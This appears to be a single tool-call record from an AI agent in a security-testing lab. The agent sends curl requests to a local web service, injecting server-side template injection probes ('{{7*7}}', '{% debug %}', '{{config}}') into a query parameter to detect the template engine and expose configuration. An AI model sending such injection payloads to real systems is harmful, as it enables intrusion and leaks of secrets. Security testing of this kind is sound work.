# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 测试{{7*7}}确认SSTI存在并判断引擎类型","directly_call_identifier":"ssti_probe_basic_math","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"echo '=== Test 1: {{7*7}} ===' \u0026\u0026 curl -s --noproxy '*' -H 'Host: localhost' 'http://127.0.0.1:32779/greet/?name={{7*7}}' \u0026\u0026 echo '' \u0026\u0026 echo '=== Test 2: {% debug %} ===' \u0026\u0026 curl -s --noproxy '*' -H 'Host: localhost' 'http://127.0.0.1:32779/greet/?name={%%20debug%%20}' \u0026\u0026 echo '' \u0026\u0026 echo '=== Test 3: {{config}} ===' \u0026\u0026 curl -s --noproxy '*' -H 'Host: localhost' 'http://127.0.0.1:32779/greet/?name={{config}}'","timeout":15}}
```

